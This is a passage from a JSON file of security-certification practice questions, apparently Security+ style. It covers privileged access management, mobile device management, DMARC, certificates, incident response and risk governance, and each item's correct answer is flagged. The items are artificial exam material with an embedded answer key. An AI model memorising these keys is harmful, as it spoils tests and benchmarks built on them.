4.6"},{"id":"r080","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"An auditor finds dozens of shared administrator passwords in spreadsheets. The company deploys PAM to vault these credentials, check them out per session and record admin sessions. What does PAM primarily control?","options":[{"id":"A","text":"Access to admin and high-privilege accounts","correct":true},{"id":"B","text":"Encryption of email between administrators","correct":false},{"id":"C","text":"Badge access to the server room and data hall","correct":false},{"id":"D","text":"Wireless authentication for administrator laptops","correct":false}],"explanation":"PAM manages and monitors access to privileged accounts to prevent misuse.","reference":"Objective 4.6"},{"id":"r081","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"A company wants employees to sign in with a biometric unlock on their laptop, backed by a device-bound cryptographic key, with no password to type or phish. Which authentication approach is this?","options":[{"id":"A","text":"Passwordless (FIDO2/passkeys)","correct":true},{"id":"B","text":"SSO","correct":false},{"id":"C","text":"TOTP","correct":false},{"id":"D","text":"RADIUS","correct":false}],"explanation":"Passwordless auth using FIDO2/passkeys replaces passwords with cryptographic keys.","reference":"Objective 4.6"},{"id":"r082","type":"mcq-single","domain":"4.0","obj":"4.8","stem":"Following a breach of the finance systems, the threat has been eradicated. The admin is now rebuilding finance servers from hardened images and restoring validated data. Which incident response phase is this?","options":[{"id":"A","text":"Lessons learned","correct":false},{"id":"B","text":"Containment","correct":false},{"id":"C","text":"Analysis","correct":false},{"id":"D","text":"Recovery","correct":true}],"explanation":"Building new servers to restore financial systems is part of Recovery.","reference":"Objective 4.8"},{"id":"r083","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A company needs to enforce screen lock, track lost phones by GPS and keep corporate apps separate from personal apps on employee phones. Which solution implements all of these?","options":[{"id":"A","text":"Network segmentation","correct":false},{"id":"B","text":"Biometrics","correct":false},{"id":"C","text":"MDM solution","correct":true},{"id":"D","text":"COPE deployment","correct":false}],"explanation":"MDM provides centralized control including auto-lock, location tracking, and containerization.","reference":"Objective 4.1"},{"id":"r084","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A technician applies an approved patch to the first of 50 servers during the change window. The web service on that server now fails with a critical error. What should the technician do NEXT?","options":[{"id":"A","text":"Contact stakeholders","correct":false},{"id":"B","text":"Test in lab","correct":false},{"id":"C","text":"Follow backout plan","correct":true},{"id":"D","text":"Evaluate impact analysis","correct":false}],"explanation":"When a change fails in production, immediately follow the backout plan to restore service.","reference":"Objective 4.1"},{"id":"r085","type":"mcq-single","domain":"4.0","obj":"4.9","stem":"Seized laptops are passed from the on-site responder to a forensic lab and then to outside counsel. Each transfer is documented with a signature, date and time. Which concept does this documentation support?","options":[{"id":"A","text":"Legal hold","correct":false},{"id":"B","text":"Chain of custody","correct":true},{"id":"C","text":"Data classification","correct":false},{"id":"D","text":"Incident timeline","correct":false}],"explanation":"Chain of custody documents who handled evidence, when, and how, ensuring integrity.","reference":"Objective 4.9"},{"id":"r086","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"Someone plugged an unauthorized wireless router into a conference room wall jack. The network team wants the switch to allow only the known MAC address on each port and shut the port down otherwise. Which feature should be enabled?","options":[{"id":"A","text":"Port security","correct":true},{"id":"B","text":"VLAN trunking","correct":false},{"id":"C","text":"Spanning tree","correct":false},{"id":"D","text":"Link aggregation","correct":false}],"explanation":"Port security restricts switch port access based on MAC addresses.","reference":"Objective 4.5"},{"id":"r087","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"Two partner companies want employees of each to access the other's project portal using their own home-organization credentials, with trust established between the two identity providers. Which capability enables this?","options":[{"id":"A","text":"MFA","correct":false},{"id":"B","text":"SSO","correct":false},{"id":"C","text":"RBAC","correct":false},{"id":"D","text":"Federation","correct":true}],"explanation":"Federation extends SSO across organizational boundaries using trust relationships.","reference":"Objective 4.6"},{"id":"r088","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A user installs a custom ROM that roots their corporate-managed Android phone. Which security risk MOST concerns the mobile administrator?","options":[{"id":"A","text":"Bypass of vendor security controls and MDM enforcement","correct":true},{"id":"B","text":"Slightly faster performance from removing vendor bloatware","correct":false},{"id":"C","text":"Improved battery life from custom kernel tuning","correct":false},{"id":"D","text":"Faster OS updates delivered outside the carrier's schedule","correct":false}],"explanation":"Rooting removes the controls MDM relies on to enforce policy and protect data.","reference":"Objective 4.1"},{"id":"r089","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"A mail gateway receives messages claiming to come from the company's domain but sent from a server not listed in its records. The domain owner wants to specify whether such mail is quarantined or rejected. Which mechanism defines this?","options":[{"id":"A","text":"DMARC","correct":true},{"id":"B","text":"SPF","correct":false},{"id":"C","text":"NAC","correct":false},{"id":"D","text":"DKIM","correct":false}],"explanation":"DMARC determines disposition of messages failing SPF and/or DKIM checks.","reference":"Objective 4.5"},{"id":"r090","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"Before a remote VPN session is established, the client is checked for a current OS patch level and running EDR; non-compliant devices are denied. Which mitigation technique is this?","options":[{"id":"A","text":"Encryption","correct":false},{"id":"B","text":"Decommissioning","correct":false},{"id":"C","text":"Least privilege","correct":false},{"id":"D","text":"Configuration enforcement","correct":true}],"explanation":"Posture assessment during VPN login is configuration enforcement.","reference":"Objective 4.5"},{"id":"r091","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"Investigators found that departing employees copied customer lists to personal USB drives. The security admin wants the BEST technical method to stop this on all corporate Windows laptops. Which should be implemented?","options":[{"id":"A","text":"Monitor usage in firewall logs","correct":false},{"id":"B","text":"Only allow apps without removable media","correct":false},{"id":"C","text":"OS policy to block removable media","correct":true},{"id":"D","text":"Block in UTM","correct":false}],"explanation":"An OS-level security policy to block removable media prevents USB-based data exfiltration.","reference":"Objective 4.1"},{"id":"r092","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"An audit finds four unpatched file servers with a remotely exploitable flaw. Patching requires a vendor-certified update that will take two weeks. What is the BEST interim response?","options":[{"id":"A","text":"Buy cyber insurance","correct":false},{"id":"B","text":"Implement exception","correct":false},{"id":"C","text":"Move to protected segment","correct":true},{"id":"D","text":"Hire third-party audit","correct":false}],"explanation":"Moving unpatched servers to a protected network segment limits exposure while patches are tested.","reference":"Objective 4.5"},{"id":"r093","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"A US clinic stores patient diagnoses and billing records in a new cloud application. Which regulation primarily governs the privacy of this data?","options":[{"id":"A","text":"GDPR","correct":false},{"id":"B","text":"HIPAA","correct":true},{"id":"C","text":"PCI-DSS","correct":false},{"id":"D","text":"SOX","correct":false}],"explanation":"HIPAA establishes standards for protecting sensitive patient health information.","reference":"Objective 5.4"},{"id":"r094","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A beverage company's recipe is its most valuable asset and must be limited to a handful of named employees under strict need-to-know. Under a typical commercial scheme with Public, Internal, Confidential and Restricted levels, how should the recipe be classified?","options":[{"id":"A","text":"Confidential","correct":false},{"id":"B","text":"Restricted","correct":true},{"id":"C","text":"Internal","correct":false},{"id":"D","text":"Public","correct":false}],"explanation":"The most sensitive commercial data, limited to named people on a need-to-know basis, is classified Restricted. Confidential is for sensitive data with wider internal distribution; Internal and Public are lower.","reference":"Objective 5.1"},{"id":"r095","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"Two universities want a formal document describing their broad intent to collaborate on research. It will outline the relationship but not specify detailed services or penalties. Which document fits?","options":[{"id":"A","text":"SLA","correct":false},{"id":"B","text":"SOW","correct":false},{"id":"C","text":"MOA","correct":true},{"id":"D","text":"NDA","correct":false}],"explanation":"A Memorandum of Agreement (MOA) is a broad formal agreement between organizations.","reference":"Objective 5.3"},{"id":"r096","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"During its annual meeting, leadership walks through a simulated ransomware outage scenario on paper, discussing who would make each decision. No systems are touched. What type of exercise is this?","options":[{"id":"A","text":"Capacity planning","correct":false},{"id":"B","text":"Tabletop exercise","correct":true},{"id":"C","text":"Business impact analysis","correct":false},{"id":"D","text":"Continuity of operations","correct":false}],"explanation":"A tabletop exercise is discussion-based, walking through a simulated scenario.","reference":"Objective 5.2"},{"id":"r097","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"The risk committee wants one document listing each identified risk, its owner, likelihood, impact and current mitigation status so progress can be tracked quarterly. Which document is this?","options":[{"id":"A","text":"Risk register","correct":true},{"id":"B","text":"Incident report","correct":false},{"id":"C","text":"Audit log","correct":false},{"id":"D","text":"Change management form","correct":false}],"explanation":"A risk register tracks risks, their assessments, and mitigation plans.","reference":"Objective 5.2"},{"id":"r098","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A European subsidiary must designate someone accountable for overseeing compliance with data privacy law and serving as the contact for regulators. Which role is this?","options":[{"id":"A","text":"Chief Information Security Officer","correct":false},{"id":"B","text":"Network Admin","correct":false},{"id":"C","text":"Chief Compliance Auditor","correct":false},{"id":"D","text":"Data Privacy Officer","correct":true}],"explanation":"The DPO oversees data protection strategy and compliance with regulations like GDPR.","reference":"Objective 5.1"},{"id":"r099","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"The board states it will accept moderate risk to launch products quickly, but will not accept any risk to customer payment data. What is the board defining?","options":[{"id":"A","text":"Risk appetite","correct":true},{"id":"B","text":"Risk register","correct":false},{"id":"C","text":"Risk transfer","correct":false},{"id":"D","text":"Risk reporting","correct":false}],"explanation":"Risk appetite describes how willing an organization is to accept risk.","reference":"Objective 5.2"},{"id":"r100","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A retailer hires 200 seasonal staff each winter. The auditor wants assurance their accounts cannot be used after their contracts end. What should be validated?","options":[{"id":"A","text":"Confirm no unauthorized admin access","correct":false},{"id":"B","text":"Validate lockout policy","correct":false},{"id":"C","text":"Validate offboarding processes","correct":true},{"id":"D","text":"Create 24h auth report","correct":false}],"explanation":"Validating offboarding procedures ensures former employees lose all system access.","reference":"Objective 5.1"},{"id":"r101","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"During a breach, the IR team realized nobody knew when to inform legal, executives or customers. The CISO wants the plan updated to fix this. Which element should be added?","options":[{"id":"A","text":"A detailed technical runbook for the SOC analysts only","correct":false},{"id":"B","text":"Stakeholder notification and escalation paths","correct":true},{"id":"C","text":"Pre-approved press release templates for marketing","correct":false},{"id":"D","text":"A list of vendor contract renewal and expiry dates","correct":false}],"explanation":"Incident communication plans define who to notify, when, and escalation paths.","reference":"Objective 5.1"},{"id":"r102","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A software company wants to formalize how code is designed, reviewed, tested and released, with security gates at each stage. Which policy should it create?","options":[{"id":"A","text":"Business continuity","correct":false},{"id":"B","text":"Acceptable use","correct":false},{"id":"C","text":"Development lifecycle","correct":true},{"id":"D","text":"Incident response","correct":false}],"explanation":"SDLC policies formalize how software is designed, developed, and deployed.","reference":"Objective 5.1"},{"id":"r103","type":"mcq-single","domain":"5.0","obj":"5.4","stem":"A utility compiles quarterly emissions and customer outage reports that it is legally required to submit to a government agency. How should this data be categorized?","options":[{"id":"A","text":"Data in use","correct":false},{"id":"B","text":"Obfuscated","correct":false},{"id":"C","text":"Regulated","correct":true},{"id":"D","text":"Trade secrets","correct":false}],"explanation":"Data required for government reporting is regulated data.","reference":"Objective 5.4"},{"id":"r104","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"A mobile app's REST API returns full customer objects, including internal fields, and accepts long-lived tokens that never expire. Which security concern is MOST relevant to this API?","options":[{"id":"A","text":"Missing physical security on the API servers' switch ports","correct":false},{"id":"B","text":"Excessive cable length between the API gateway and servers","correct":false},{"id":"C","text":"Broken authentication and excessive data exposure","correct":true},{"id":"D","text":"Lack of full-disk encryption on the API hosts","correct":false}],"explanation":"REST APIs are vulnerable to broken auth, excessive data exposure, and injection.","reference":"Objective 5.3"},{"id":"r105","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"An organization is drafting a BYOD policy. Which risk should the policy address as the GREATEST?","options":[{"id":"A","text":"Higher hardware procurement costs for replacement devices","correct":false},{"id":"B","text":"Slower adoption of operating system updates by employees","correct":false},{"id":"C","text":"Lower employee satisfaction with mandatory device controls","correct":false},{"id":"D","text":"Commingling of personal and corporate data on devices the org cannot fully control","correct":true}],"explanation":"Mixing data on uncontrolled devices is the defining BYOD risk because it directly threatens corporate data confidentiality.","reference":"Objective 5.1"},{"id":"r106","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"A registrar enables a DNS extension that signs zone records so resolvers can verify the answers came from the authoritative source and were not altered. What does this extension provide?","options":[{"id":"A","text":"Authentication of DNS responses","correct":true},{"id":"B","text":"Encryption of DNS queries between client and resolver","correct":false},{"id":"C","text":"Load balancing of DNS queries across name servers","correct":false},{"id":"D","text":"Transport of DNS queries over HTTPS on port 443","correct":false}],"explanation":"DNSSEC adds digital signatures to DNS data to authenticate responses.","reference":"Objective 4.5"},{"id":"r107","type":"mcq-single","domain":"4.0","obj":"4.5","stem":"Employees working from home want their DNS lookups protected from eavesdropping by their home ISP, using standard HTTPS ports. Which technology encrypts the queries?","options":[{"id":"A","text":"DNS over HTTPS (DoH)","correct":true},{"id":"B","text":"DNSSEC","correct":false},{"id":"C","text":"DNS amplification","correct":false},{"id":"D","text":"Split DNS","correct":false}],"explanation":"DNS over HTTPS encrypts DNS queries inside HTTPS connections.","reference":"Objective 4.5"},{"id":"r108","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A privacy officer wants to stop the local ISP from logging which sites employees resolve from a remote office. Which control BEST addresses this?","options":[{"id":"A","text":"Enable DNS over HTTPS so resolution is encrypted in TLS","correct":true},{"id":"B","text":"Switch the office to faster recursive resolvers","correct":false},{"id":"C","text":"Increase DNS cache TTLs","correct":false},{"id":"D","text":"Use round-robin DNS load balancing","correct":false}],"explanation":"DoH wraps DNS in HTTPS, hiding queries from on-path observers like the ISP.","reference":"Objective 3.2"},{"id":"r109","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"Employees currently join Wi-Fi with a shared password. The network admin wants each user to authenticate with their own directory credentials through a RADIUS server. Which standard should be configured?","options":[{"id":"A","text":"WPA3","correct":false},{"id":"B","text":"802.1X","correct":true},{"id":"C","text":"PSK","correct":false},{"id":"D","text":"MFA","correct":false}],"explanation":"802.1X provides port-based network access control using corporate credentials via RADIUS.","reference":"Objective 4.6"},{"id":"r110","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A company wants visibility into which SaaS applications employees use and to enforce DLP and access policies between users and those cloud services. Which solution provides this?","options":[{"id":"A","text":"Web application firewall (WAF)","correct":false},{"id":"B","text":"Network access control (NAC)","correct":false},{"id":"C","text":"Next-generation firewall at the data center","correct":false},{"id":"D","text":"Cloud access security broker (CASB)","correct":true}],"explanation":"CASBs enforce security policies including DLP, access control, and threat protection.","reference":"Objective 3.1"},{"id":"r111","type":"mcq-single","domain":"5.0","obj":"5.1","stem":"A company uses IaaS, PaaS and SaaS offerings from different providers. Which responsibility remains with the customer in ALL three models?","options":[{"id":"A","text":"Physical security of the provider's facilities","correct":false},{"id":"B","text":"Data classification and access control","correct":true},{"id":"C","text":"Patching the hypervisor that hosts the workloads","correct":false},{"id":"D","text":"Redundancy of the provider's network backbone","correct":false}],"explanation":"Data classification and access control are always the customer's responsibility.","reference":"Objective 5.1"},{"id":"r112","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A company runs www, mail, shop and support under example.com and wants one certificate that covers all of these hosts and future subdomains. Which certificate type should be purchased?","options":[{"id":"A","text":"Self-signed","correct":false},{"id":"B","text":"Wildcard certificate","correct":true},{"id":"C","text":"Root of trust","correct":false},{"id":"D","text":"CRL certificate","correct":false}],"explanation":"A wildcard certificate covers all subdomains of a domain.","reference":"Objective 1.4"},{"id":"r113","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A relying party needs to know whether a presented X.509 certificate has been invalidated before its expiration date. Which artifact provides this information?","options":[{"id":"A","text":"The certificate trust anchor list stored in the browser","correct":false},{"id":"B","text":"The certificate signing request that the server submitted","correct":false},{"id":"C","text":"The certificate template that the issuing CA used","correct":false},{"id":"D","text":"A Certificate Revocation List (CRL) or OCSP response","correct":true}],"explanation":"CRLs (and OCSP) are the published mechanism for distributing pre-expiry revocation status.","reference":"Objective 1.4"},{"id":"r114","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A banking app should refuse any TLS certificate for its API other than the specific public key the developers expect, even if a trusted CA issues a different one. Which technique is this, and what does it defend against?","options":[{"id":"A","text":"OCSP stapling; expired certificates","correct":false},{"id":"B","text":"Key stretching; brute-force attacks","correct":false},{"id":"C","text":"Wildcard certificates; subdomain spoofing","correct":false},{"id":"D","text":"Certificate pinning; rogue or mis-issued certificates","correct":true}],"explanation":"Pinning makes the client accept only the expected certificate or public key, which defeats rogue or mis-issued certificates even when a trusted CA signs them.","reference":"Objective 1.4"},{"id":"r115","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A server's long-term private key is stolen, but because each TLS session used ephemeral Diffie-Hellman keys, captured past sessions still cannot be decrypted. What does perfect forward secrecy provide in this situation?","options":[{"id":"A","text":"Faster bulk encryption of each TLS session","correct":false},{"id":"B","text":"Backward compatibility with older TLS clients","correct":false},{"id":"C","text":"Validation of the full certificate chain to the root","correct":false},{"id":"D","text":"Session keys safe even if long-term key compromised","correct":true}],"explanation":"PFS ensures compromise of long-term keys does not compromise past session keys.","reference":"Objective 1.4"},{"id":"r116","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"Auditors want to understand why altering an old transaction in a blockchain ledger would be detected. Which property provides this integrity?","options":[{"id":"A","text":"Centralized authority","correct":false},{"id":"B","text":"Secret key sharing","correct":false},{"id":"C","text":"Cryptographic hash chaining","correct":true},{"id":"D","text":"Data compression","correct":false}],"explanation":"Each block contains a hash of the previous block, creating a tamper-evident chain.","reference":"Objective 3.3"},{"id":"r117","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A company runs IPv4 and IPv6 side by side. The firewall has strict IPv4 rules but no IPv6 policy, and an attacker reached internal hosts over IPv6. Which issue does this illustrate?","options":[{"id":"A","text":"Dual-stack creating bypass paths","correct":true},{"id":"B","text":"IPv6 traffic cannot be encrypted with IPsec","correct":false},{"id":"C","text":"Firewalls cannot filter IPv6 packets","correct":false},{"id":"D","text":"IPv6 addresses are too short to segment properly","correct":false}],"explanation":"Dual-stack (IPv4+IPv6) can create unmonitored IPv6 paths bypassing IPv4 controls.","reference":"Objective 3.2"},{"id":"r118","type":"mcq-single","domain":"4.0","obj":"4.2","stem":"A company buys smartphones for its field technicians, installs the work apps and manages them centrally, but allows the technicians to use the phones personally as well. Which deployment model is this?","options":[{"id":"A","text":"COPE","correct":true},{"id":"B","text":"CYOD","correct":false},{"id":"C","text":"SSO","correct":false},{"id":"D","text":"BYOD","correct":false}],"explanation":"COPE (corporately owned, personally enabled): the company buys and manages the device but allows personal use. BYOD is employee-owned; CYOD lets employees choose from an approved company-owned list.","reference":"Objective 4.2"},{"id":"r119","type":"mcq-single","domain":"4.0","obj":"4.2","stem":"A technician wipes decommissioned hard drives with a utility that overwrites every sector before disposal. Which asset-management practice does this satisfy?","options":[{"id":"A","text":"Chain of custody","correct":false},{"id":"B","text":"Media sanitization","correct":true},{"id":"C","text":"Data masking","correct":false},{"id":"D","text":"Tokenization","correct":false}],"explanation":"Proper media sanitization (overwriting/wiping or shredding) prevents data remanence on retired hardware, a core asset-disposal control.","reference":"Objective 4.2"},{"id":"r120","type":"mcq-single","domain":"4.0","obj":"4.2","stem":"An auditor finds unencrypted USB drives containing customer PII were shipped to a branch office. Which asset-management control would have BEST prevented this exposure?","options":[{"id":"A","text":"Installing a host firewall","correct":false},{"id":"B","text":"Rotating service account passwords","correct":false},{"id":"C","text":"Enforcing encryption on removable media","correct":true},{"id":"D","text":"Enabling MAC filtering","correct":false}],"explanation":"Data asset management requires controlling how data-bearing assets are stored and moved; enforcing encryption on removable media protects data in transit/at rest.","reference":"Objective 4.2"},{"id":"r121","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"The CISO suspects employees are uploading files to unapproved cloud storage apps. Which tool provides visibility into sanctioned and unsanctioned cloud app usage?","options":[{"id":"A","text":"WAF","correct":false},{"id":"B","text":"IDS","correct":false},{"id":"C","text":"CASB","correct":true},{"id":"D","text":"NAC","correct":false}],"explanation":"A CASB monitors and controls cloud application usage.","reference":"Objective 4.4"},{"id":"r122","type":"mcq-single","domain":"5.0","obj":"5.3","stem":"A software company wants customers to log in to its portal using their existing Google or Microsoft accounts instead of creating new credentials. Which approach should be implemented?","options":[{"id":"A","text":"Federation","correct":true},{"id":"B","text":"802.1X","correct":false},{"id":"C","text":"EAP","correct":false},{"id":"D","text":"SSO","correct":false}],"explanation":"Federation allows using credentials from another organization through trust relationships.","reference":"Objective 5.3"},{"id":"r123","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A firewall log shows: action=block, threat=Trojan.Gen, src=203.0.113.40:80, dst=10.1.4.22:52144. What does this entry indicate?","options":[{"id":"A","text":"Victim IP is the external address","correct":false},{"id":"B","text":"A DDoS was blocked","correct":false},{"id":"C","text":"Trojan blocked but file got through","correct":false},{"id":"D","text":"A download was blocked from a web server","correct":true}],"explanation":"The AV gateway blocked a trojan download from an external web server (port 80).","reference":"Objective 2.4"},{"id":"r124","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"An embedded controller has a memory leak in its logging service. After several days, available memory is exhausted, the watchdog reboots the device, and the cycle repeats. Which vulnerability is this?","options":[{"id":"A","text":"Race condition","correct":false},{"id":"B","text":"Resource exhaustion","correct":true},{"id":"C","text":"Memory injection","correct":false},{"id":"D","text":"Malicious update","correct":false}],"explanation":"A leak that steadily consumes memory until the device fails is resource exhaustion (resource consumption). A race condition depends on the timing of two operations, not on gradual depletion.","reference":"Objective 2.3"},{"id":"r125","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"A file owner on a Windows share grants read-only access to three specific colleagues using the file's security tab. No central policy dictates the decision. Which access control model is this?","options":[{"id":"A","text":"Mandatory","correct":false},{"id":"B","text":"Attribute-based","correct":false},{"id":"C","text":"Discretionary","correct":true},{"id":"D","text":"Role-based","correct":false}],"explanation":"DAC allows the owner to set individual permissions on their own files.","reference":"Objective 2.5"},{"id":"r126","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A law firm adds digital signatures to every outgoing email so recipients can confirm the message was not changed in transit. Which security property does the signature primarily provide in this case?","options":[{"id":"A","text":"Confidentiality","correct":false},{"id":"B","text":"Integrity","correct":true},{"id":"C","text":"Authentication","correct":false},{"id":"D","text":"Availability","correct":false}],"explanation":"Digital signatures on emails verify the message has not been altered (integrity).","reference":"Objective 3.3"},{"id":"r127","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"An architect is listing protocols that encrypt data as it moves across the network. Which of the following does NOT belong on this list?","options":[{"id":"A","text":"TLS","correct":false},{"id":"B","text":"IPSec","correct":false},{"id":"C","text":"SSH","correct":false},{"id":"D","text":"SAML","correct":true}],"explanation":"SAML is an authentication/authorization protocol, not a transport encryption protocol.","reference":"Objective 3.3"},{"id":"r128","type":"mcq-single","domain":"4.0","obj":"4.7","stem":"A DBA receives a text message within seconds whenever someone changes access rights on the production database, without anyone having to check a report. Which capability does this alert demonstrate?","options":[{"id":"A","text":"Maintenance window","correct":false},{"id":"B","text":"Attestation and acknowledgment","correct":false},{"id":"C","text":"Automation","correct":true},{"id":"D","text":"External audit","correct":false}],"explanation":"Automated alerts triggered by access changes are a form of security automation.","reference":"Objective 4.7"},{"id":"r129","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"A security engineer schedules authenticated scans every month, tracks findings to closure and reports remediation times to management. Which program are these activities part of?","options":[{"id":"A","text":"Threat hunting","correct":false},{"id":"B","text":"Vulnerability management","correct":true},{"id":"C","text":"Penetration testing","correct":false},{"id":"D","text":"Incident response","correct":false}],"explanation":"Regular vulnerability scanning is a core vulnerability management activity.","reference":"Objective 4.3"},{"id":"r130","type":"mcq-multi","domain":"5.0","obj":"5.4","stem":"**SELECT THREE.** An insurance company's audit requires that user logins be allowed only from approved countries, that after-hours logins be prevented, and that authentication records from all systems be reviewable in one place. Which THREE controls should be implemented?","options":[{"id":"A","text":"Geolocation-based login restrictions","correct":true},{"id":"B","text":"Require government ID during onboarding","correct":false},{"id":"C","text":"Increase password complexity","correct":false},{"id":"D","text":"Monthly permission audits","correct":false},{"id":"E","text":"Centralize logs on a SIEM","correct":true},{"id":"F","text":"Archive disabled account keys","correct":false},{"id":"G","text":"Time-of-day login restrictions","correct":true}],"explanation":"IP/GPS restrictions, SIEM log consolidation, and time-of-day restrictions meet all requirements.","reference":"Objective 5.4","selectCount":3},{"id":"r131","type":"mcq-single","domain":"5.0","obj":"5.2","stem":"After a web server compromise, the investigator traces the entry point to an OS vulnerability that had a patch available for six months but was never applied. Which activity produced this finding?","options":[{"id":"A","text":"E-discovery","correct":false},{"id":"B","text":"Root cause analysis","correct":true},{"id":"C","text":"Risk appetite","correct":false},{"id":"D","text":"Data subject","correct":false}],"explanation":"Identifying the known vulnerability as the cause is root cause analysis.","reference":"Objective 5.2"},{"id":"r132","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"Every SSH login to the company's servers displays a message that access is monitored and unauthorized use will be prosecuted. What kind of control is this message?","options":[{"id":"A","text":"Preventive","correct":false},{"id":"B","text":"Corrective","correct":false},{"id":"C","text":"Deterrent","correct":true},{"id":"D","text":"Detective","correct":false}],"explanation":"Login banners deter unauthorized use by warning about legal consequences.","reference":"Objective 2.5"},{"id":"r133","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"A file integrity monitoring tool sends an alert when a configuration file on a web server changes outside a change window. It does not block the change. Which control type is this?","options":[{"id":"A","text":"Preventive","correct":false},{"id":"B","text":"Deterrent","correct":false},{"id":"C","text":"Directive","correct":false},{"id":"D","text":"Detective","correct":true}],"explanation":"FIM detects unauthorized changes to files — a detective control.","reference":"Objective 4.4"},{"id":"r134","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A web server breach exposed the private keys for the company's TLS certificates. The keys cannot be trusted any longer. What should the security admin do with the certificates?","options":[{"id":"A","text":"Reissue with changed hostnames","correct":false},{"id":"B","text":"Replace with self-signed certs","correct":false},{"id":"C","text":"Revoke and place on CRL","correct":true},{"id":"D","text":"Replace with wildcard certs","correct":false}],"explanation":"Exposed private keys require immediate certificate revocation and CRL listing.","reference":"Objective 1.4"},{"id":"r135","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A warehouse wants a physical control that records and alerts on activity at the loading dock after hours, rather than stopping entry. Which control is detective?","options":[{"id":"A","text":"Fencing","correct":false},{"id":"B","text":"Video surveillance","correct":true},{"id":"C","text":"Lighting","correct":false},{"id":"D","text":"Bollards","correct":false}],"explanation":"Video surveillance detects and records security incidents — a detective control.","reference":"Objective 3.1"},{"id":"r136","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A web admin runs: openssl req -new -newkey rsa:2048 -nodes -keyout server.key -out server.csr. What has the admin produced to send to the certificate authority?","options":[{"id":"A","text":"Created a CSR","correct":true},{"id":"B","text":"Created a revocation request","correct":false},{"id":"C","text":"Signed a CSR","correct":false},{"id":"D","text":"Updated OCSP record","correct":false}],"explanation":"This OpenSSL command generates a new key pair and certificate signing request.","reference":"Objective 1.4"},{"id":"r137","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A web application must check in real time whether a client certificate has been revoked, without downloading a full revocation list each time. Which protocol should it use?","options":[{"id":"A","text":"TLS","correct":false},{"id":"B","text":"OCSP","correct":true},{"id":"C","text":"OCRS","correct":false},{"id":"D","text":"SSL","correct":false}],"explanation":"OCSP (Online Certificate Status Protocol) validates the current status of a certificate.","reference":"Objective 4.1"},{"id":"r138","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A hardware module stores an immutable key that verifies the firmware, which then verifies the bootloader, which then verifies the OS. What is this hardware-anchored starting point called?","options":[{"id":"A","text":"Root of trust","correct":true},{"id":"B","text":"Secure initiation manager","correct":false},{"id":"C","text":"Boot hash","correct":false},{"id":"D","text":"Cryptographic boot manager","correct":false}],"explanation":"A root of trust is the foundation of the secure boot chain of verification.","reference":"Objective 3.2"},{"id":"r139","type":"mcq-single","domain":"1.0","obj":"1.3","stem":"The change board wants every change handled with the same documented steps, approvals and checklists so results are consistent no matter who performs the work. What should the board publish?","options":[{"id":"A","text":"Standard operating procedures","correct":true},{"id":"B","text":"Change plan","correct":false},{"id":"C","text":"Fixed operating procedures","correct":false},{"id":"D","text":"Backout plan","correct":false}],"explanation":"SOPs ensure a consistent process is followed for every change.","reference":"Objective 1.3"},{"id":"r140","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"A newly hired CISO compares current controls against the NIST CSF to find which expected controls are missing or immature, and calls the exercise a gap analysis. What does a gap analysis examine?","options":[{"id":"A","text":"Misconfigured services","correct":false},{"id":"B","text":"Unpatched systems","correct":false},{"id":"C","text":"Legal requirements vs program","correct":false},{"id":"D","text":"Security program vs best practices","correct":true}],"explanation":"Gap analysis compares the current security program against best practices or standards.","reference":"Objective 5.5"},{"id":"r141","type":"mcq-single","domain":"5.0","obj":"5.5","stem":"A payment processor must have its controls evaluated by an independent firm that has no financial interest in the outcome, as required by its customers. Which type of audit is this?","options":[{"id":"A","text":"Internal audit","correct":false},{"id":"B","text":"Self-assessment","correct":false},{"id":"C","text":"Demonstration","correct":false},{"id":"D","text":"External audit","correct":true}],"explanation":"External audits are conducted by independent third parties, adding credibility to compliance claims.","reference":"Objective 5.5"},{"id":"r142","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A logging administrator needs log files to prove later that they were created by the logging server and have not been modified. Which sequence BEST provides this nonrepudiation?","options":[{"id":"A","text":"Encrypt then hash","correct":false},{"id":"B","text":"Hash then digitally sign","correct":true},{"id":"C","text":"Digitally sign then 